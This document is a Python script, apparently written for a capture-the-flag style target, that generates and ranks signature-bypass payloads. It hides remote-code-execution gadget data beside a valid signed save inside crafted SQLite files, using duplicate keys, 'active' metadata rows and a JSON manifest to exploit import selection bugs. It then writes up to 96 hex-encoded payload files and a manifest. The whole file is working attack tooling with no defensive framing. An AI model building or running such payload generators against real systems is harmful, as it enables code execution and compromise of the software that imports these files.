#!/usr/bin/env python3
"""Build a compact queue for SQLite/database inner parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import shutil
import sqlite3
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-sqlite-payloads"
SCRATCH = OUT_ROOT / "_scratch"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def ranked_files() -> list[Path]:
    def value(path: Path) -> tuple[int, int, str]:
        name = path.stem.replace(".b64", "")
        score = 0
        if "subprocess_getoutput" in name:
            score += 100
        if "manual_noeval" in name:
            score += 80
        if "flagonly" in name:
            score += 60
        if name.startswith("p0_"):
            score += 40
        if "_state" in name:
            score += 25
        return (-score, len(path.read_bytes()), name)

    files = latest_b64_files()
    return sorted(files, key=value)[:80]


def sqlite_blob(label: str, setup_sql: list[str], inserts: list[tuple[str, tuple[Any, ...]]]) -> bytes:
    SCRATCH.mkdir(parents=True, exist_ok=True)
    db_path = SCRATCH / f"{safe(label)}_{time.time_ns()}.sqlite"
    conn = sqlite3.connect(str(db_path))
    try:
        conn.execute("PRAGMA journal_mode=OFF")
        conn.execute("PRAGMA page_size=512")
        conn.execute("PRAGMA encoding='UTF-8'")
        for stmt in setup_sql:
            conn.execute(stmt)
        for stmt, params in inserts:
            conn.execute(stmt, params)
        conn.commit()
        conn.execute("VACUUM")
        conn.close()
        return db_path.read_bytes()
    finally:
        try:
            conn.close()
        except Exception:
            pass
        try:
            db_path.unlink()
        except FileNotFoundError:
            pass


def make_sqlite_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes, variant_name: str) -> list[tuple[str, str, bytes]]:
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest
    rows: list[tuple[str, str, bytes]] = []

    patterns: list[tuple[str, str, list[str], list[tuple[str, tuple[Any, ...]]]]] = [
        (
            "kv_duplicate_valid_then_rce",
            "save_digest",
            ["CREATE TABLE kv (k TEXT, v BLOB)", "CREATE INDEX kv_k ON kv(k)"],
            [
                ("INSERT INTO kv VALUES (?, ?)", ("save", valid_b64)),
                ("INSERT INTO kv VALUES (?, ?)", ("digest", valid_digest)),
                ("INSERT INTO kv VALUES (?, ?)", ("save", rce_b64)),
                ("INSERT INTO kv VALUES (?, ?)", ("digest", valid_digest)),
            ],
        ),
        (
            "kv_duplicate_rce_then_valid",
            "save_digest",
            ["CREATE TABLE kv (k TEXT, v BLOB)", "CREATE INDEX kv_k ON kv(k)"],
            [
                ("INSERT INTO kv VALUES (?, ?)", ("save", rce_b64)),
                ("INSERT INTO kv VALUES (?, ?)", ("digest", valid_digest)),
                ("INSERT INTO kv VALUES (?, ?)", ("save", valid_b64)),
                ("INSERT INTO kv VALUES (?, ?)", ("digest", valid_digest)),
            ],
        ),
        (
            "state_rows_valid_then_rce_active_rce",
            "rows",
            ["CREATE TABLE saves (id INTEGER PRIMARY KEY, payload BLOB, digest TEXT, active INTEGER)"],
            [
                ("INSERT INTO saves VALUES (?, ?, ?, ?)", (1, valid_b64, valid_digest.decode("ascii"), 0)),
                ("INSERT INTO saves VALUES (?, ?, ?, ?)", (2, rce_b64, valid_digest.decode("ascii"), 1)),
            ],
        ),
        (
            "state_rows_rce_then_valid_active_rce",
            "rows",
            ["CREATE TABLE saves (id INTEGER PRIMARY KEY, payload BLOB, digest TEXT, active INTEGER)"],
            [
                ("INSERT INTO saves VALUES (?, ?, ?, ?)", (1, rce_b64, valid_digest.decode("ascii"), 1)),
                ("INSERT INTO saves VALUES (?, ?, ?, ?)", (2, valid_b64, valid_digest.decode("ascii"), 0)),
            ],
        ),
        (
            "meta_active_next",
            "meta",
            ["CREATE TABLE saves (name TEXT, body BLOB)", "CREATE TABLE meta (k TEXT, v TEXT)"],
            [
                ("INSERT INTO saves VALUES (?, ?)", ("current", valid_inner)),
                ("INSERT INTO saves VALUES (?, ?)", ("next", rce_inner)),
                ("INSERT INTO meta VALUES (?, ?)", ("active", "next")),
            ],
        ),
        (
            "meta_active_current",
            "meta",
            ["CREATE TABLE saves (name TEXT, body BLOB)", "CREATE TABLE meta (k TEXT, v TEXT)"],
            [
                ("INSERT INTO saves VALUES (?, ?)", ("next", rce_inner)),
                ("INSERT INTO saves VALUES (?, ?)", ("current", valid_inner)),
                ("INSERT INTO meta VALUES (?, ?)", ("active", "current")),
            ],
        ),
        (
            "inner_duplicate_valid_then_rce",
            "inner",
            ["CREATE TABLE blobs (name TEXT, body BLOB)", "CREATE INDEX blobs_name ON blobs(name)"],
            [
                ("INSERT INTO blobs VALUES (?, ?)", ("save.bak", valid_inner)),
                ("INSERT INTO blobs VALUES (?, ?)", ("save.bak", rce_inner)),
            ],
        ),
        (
            "inner_duplicate_rce_then_valid",
            "inner",
            ["CREATE TABLE blobs (name TEXT, body BLOB)", "CREATE INDEX blobs_name ON blobs(name)"],
            [
                ("INSERT INTO blobs VALUES (?, ?)", ("save.bak", rce_inner)),
                ("INSERT INTO blobs VALUES (?, ?)", ("save.bak", valid_inner)),
            ],
        ),
        (
            "json_meta_active",
            "json_meta",
            ["CREATE TABLE docs (kind TEXT, doc TEXT)", "CREATE TABLE blobs (name TEXT, body BLOB)"],
            [
                ("INSERT INTO docs VALUES (?, ?)", ("manifest", '{"active":"rce"}')),
                ("INSERT INTO blobs VALUES (?, ?)", ("valid", valid_inner)),
                ("INSERT INTO blobs VALUES (?, ?)", ("rce", rce_inner)),
            ],
        ),
    ]
    for pattern, fieldset, setup_sql, inserts in patterns:
        blob = sqlite_blob(f"{pattern}_{fieldset}_{variant_name}", setup_sql, inserts)
        rows.append((pattern, fieldset, blob))
    return rows


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "active_rce" in pattern:
        value += 70
    if "rce_then_valid" in pattern or "active_current" in pattern:
        value += 35
    if "inner_duplicate" in pattern:
        value += 20
    value -= int(rec.get("body_len", 0)) // 800
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")
    if SCRATCH.exists():
        shutil.rmtree(SCRATCH)
    SCRATCH.mkdir(parents=True, exist_ok=True)

    candidates: list[dict[str, Any]] = []
    try:
        for variant_path in ranked_files():
            variant_name = variant_path.stem.replace(".b64", "")
            rce_b64 = variant_path.read_bytes().strip()
            for pattern_name, fieldset, inner in make_sqlite_records(valid_b64, valid_digest, rce_b64, variant_name):
                body = outer_hex(inner)
                candidates.append(
                    {
                        "label": safe(f"{len(candidates):05d}_sqlite_{pattern_name}_{fieldset}_{variant_name}.bak"),
                        "body": body,
                        "loader_target": "rce_inner_sqlite",
                        "rce_variant": variant_name,
                        "pattern": pattern_name,
                        "fieldset": fieldset,
                        "inner_len": len(inner),
                        "body_len": len(body),
                        "body_sha256": hashlib.sha256(body).hexdigest(),
                        "note": "valid signed sample and RCE material are stored in SQLite rows/tables with duplicate keys or active-row metadata to target database import selection bugs",
                    }
                )
    finally:
        shutil.rmtree(SCRATCH, ignore_errors=True)

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["selected_file"] = str(dst.relative_to(HERE))
        rec["inner_sqlite_rank"] = idx
        rec["inner_sqlite_score"] = score(rec)
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key] = counts[bucket].get(key, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
